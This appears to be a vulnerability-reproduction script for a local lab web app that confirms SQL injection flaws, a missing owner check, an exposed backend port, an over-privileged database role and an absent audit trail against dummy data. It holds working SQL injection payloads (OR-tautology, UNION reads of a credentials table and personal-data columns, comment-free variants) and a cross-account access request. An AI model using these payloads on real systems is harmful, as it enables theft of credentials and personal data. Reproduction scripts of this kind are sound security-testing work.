#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18500}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18501}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-delivery-portal-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-delivery-portal-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

# 取り違え防止：docker compose exec が操作するのが「このディレクトリから起動したコンテナ」で、
# BASE_URL がそのプロジェクトのゲートウェイであることを確かめる（同じプロジェクト名の別チェックアウトを操作しない）。
echo "=== [0] Checking that the running Compose project belongs to this checkout ==="
cids="$(docker compose ps -q)"
if [[ -z "$cids" ]]; then
  echo "ERROR: no running containers for this checkout's Compose project (run 'docker compose up -d --build' here first)" >&2
  exit 1
fi
# shellcheck disable=SC2086
docker inspect -f '{{index .Config.Labels "com.docker.compose.project"}}|{{index .Config.Labels "com.docker.compose.project.working_dir"}}' $cids \
  | python3 -c '
import os, sys
here = os.path.realpath(os.getcwd())
rows = [l.strip().split("|", 1) for l in sys.stdin if l.strip()]
bad = [wd for _, wd in rows if os.path.realpath(wd) != here]
if bad:
    sys.exit(f"ERROR: Compose project {rows[0][0]!r} was started from another directory ({bad[0]}), not {here}. "
             "Use a different COMPOSE_PROJECT_NAME / LAB_PORT for each checkout.")
print(f"Compose project: {rows[0][0]} (working dir: {here})")
'
gw_bind="$(docker compose port gateway 8080 2>/dev/null || true)"
if [[ "$gw_bind" != "127.0.0.1:${PORT}" ]]; then
  echo "ERROR: ${BASE_URL} is not this project's gateway (gateway is published at '${gw_bind}')" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d delivery_portal -t -A -c "SELECT count(*) FROM audit_events;")"

echo "=== [1] Issue 1 (SQL injection in the tag= search parameter of /api/contacts and /contacts) ==="
# 正常系：地域タグ east の現役・公開枠だけが返る（基準）
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=east" > "$TMP_DIR/normal.json"
# 攻撃1：コメントで後続条件を無効化し全件（停止・削除枠含む）を取得
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=' OR '1'='1' -- " > "$TMP_DIR/inj_or.json"
# 攻撃2：UNION で内部秘密表（接続情報）を読み出す
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=' UNION SELECT cred_name, secret_value, host_ref, 'x' FROM server_credentials -- " > "$TMP_DIR/inj_cred.json"
# 攻撃3：UNION で非公開の個人情報列を読み出す
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=' UNION SELECT contact_code, full_name, phone, email_addr FROM delivery_contacts -- " > "$TMP_DIR/inj_pii.json"
# 攻撃4：コメント記号を使わない変種（-- や UNION を弾くだけの対処では防げない）
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=' OR 1=1 OR '1'='1" > "$TMP_DIR/inj_nocomment.json"
# 攻撃5：コメントも OR も UNION も使わない条件の注入（文字列連結のままだと east の行が返る）
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=east' AND '1'='1" > "$TMP_DIR/inj_bool.json"
# 攻撃6・7：HTML 版の検索ページ /contacts も同じ連結クエリを使うため、同じ注入が成立する
curl -fsS -m 5 --get "${BASE_URL}/contacts" --data-urlencode "tag=' UNION SELECT cred_name, secret_value, host_ref, 'x' FROM server_credentials -- " > "$TMP_DIR/page_cred.html"
curl -fsS -m 5 --get "${BASE_URL}/contacts" --data-urlencode "tag=' OR 1=1 OR '1'='1" > "$TMP_DIR/page_nocomment.html"

python3 - "$TMP_DIR" <<'PY'
import json, pathlib, sys

tmp = pathlib.Path(sys.argv[1])

def load(name):
    return json.loads((tmp / name).read_text(encoding="utf-8"))

def codes_of(obj):
    return [x.get("contact_code") for x in obj.get("items", [])]

normal_codes = codes_of(load("normal.json"))
if normal_codes != ["CT-1001", "CT-1002"]:
    sys.exit(f"FAIL: normal east search should return the 2 active public rows, got {normal_codes}")

or_codes = codes_of(load("inj_or.json"))
if not ({"CT-1005", "CT-1006"} <= set(or_codes)):
    sys.exit(f"FAIL: OR-injection did not leak stopped/deleted rows, got {or_codes}")

cred_blob = json.dumps(load("inj_cred.json"), ensure_ascii=False)
if "DUMMY_LAB_NODE_CONN_SECRET_PRIMARY_DO_NOT_EXPOSE" not in cred_blob:
    sys.exit("FAIL: UNION-injection did not leak server_credentials secret")

pii_blob = json.dumps(load("inj_pii.json"), ensure_ascii=False)
if "山田 太郎" not in pii_blob or "090-0000-0011" not in pii_blob:
    sys.exit("FAIL: UNION-injection did not leak private name/phone columns")

nocomment_codes = codes_of(load("inj_nocomment.json"))
if not ({"CT-1005", "CT-1006"} <= set(nocomment_codes)):
    sys.exit(f"FAIL: comment-free OR-injection did not leak stopped/deleted rows, got {nocomment_codes}")

bool_codes = codes_of(load("inj_bool.json"))
if bool_codes != ["CT-1001", "CT-1002"]:
    sys.exit(f"FAIL: comment-free AND-injection was not evaluated as SQL (expected the east rows), got {bool_codes}")

page_cred = (tmp / "page_cred.html").read_text(encoding="utf-8")
if "DUMMY_LAB_NODE_CONN_SECRET_PRIMARY_DO_NOT_EXPOSE" not in page_cred:
    sys.exit("FAIL: UNION-injection via /contacts did not leak server_credentials secret")

page_nocomment = (tmp / "page_nocomment.html").read_text(encoding="utf-8")
if "CT-1005" not in page_nocomment or "CT-1006" not in page_nocomment:
    sys.exit("FAIL: comment-free OR-injection via /contacts did not leak stopped/deleted rows")

print(f"REPRODUCED Issue 1: SQL injection via tag= leaked stopped/deleted rows ({sorted(set(or_codes))}), "
      f"server_credentials secrets, and private PII columns. Comment-free variants and the /contacts page are injectable too.")
PY

echo "=== [2] Issue 2 (Missing owner authorization on contact detail) ==="
# tok_owner_bravo (member 2) は CT-1001 (owner member 1) の保有者ではないが詳細を取得できてしまう
curl -fsS -m 5 -H "Authorization: Bearer tok_owner_bravo" "${BASE_URL}/api/contacts/CT-1001/detail" > "$TMP_DIR/detail_other.json"

python3 - "$TMP_DIR/detail_other.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("owner_member_id") != 1 or d.get("full_name") != "山田 太郎" or "090-0000-0011" != d.get("phone"):
    sys.exit(f"FAIL: expected non-owner to read CT-1001 private detail on vulnerable main, got {d}")
print("REPRODUCED Issue 2: non-owner account (member 2) read CT-1001 private detail (name/phone/memo).")
PY

echo "=== [3] Direct backend port, over-privileged DB role, & missing audit trail ==="
api_bind="$(docker compose port api 8000 2>/dev/null || true)"
if [[ "$api_bind" != "127.0.0.1:${DIRECT_PORT}" ]]; then
  echo "FAIL: expected this project's api to publish 127.0.0.1:${DIRECT_PORT} on vulnerable main, got '${api_bind}'" >&2
  exit 1
fi
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-delivery-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-delivery-portal-lab" >&2
  exit 1
fi

# 過大権限：アプリ接続ロールが、本来参照不要な内部秘密表 server_credentials を直接 SELECT できる
secret_read="$(docker compose exec -T api python3 -c 'import os,psycopg
conn=psycopg.connect(os.environ["DATABASE_URL"])
try:
    v=conn.execute("SELECT secret_value FROM server_credentials LIMIT 1").fetchone()[0]
    print("READABLE" if "SECRET" in v else "UNEXPECTED")
except Exception:
    print("DENIED")')"
if [[ "${secret_read}" != "READABLE" ]]; then
  echo "FAIL: expected portal_app to directly read server_credentials on vulnerable main, got ${secret_read}" >&2
  exit 1
fi

post_logs="$(docker compose exec -T db psql -U postgres -d delivery_portal -t -A -c "SELECT count(*) FROM audit_events;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Issue 3 & 4: direct port ${DIRECT_PORT} is exposed, DB role can read the internal secret table, and new audit rows = 0."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
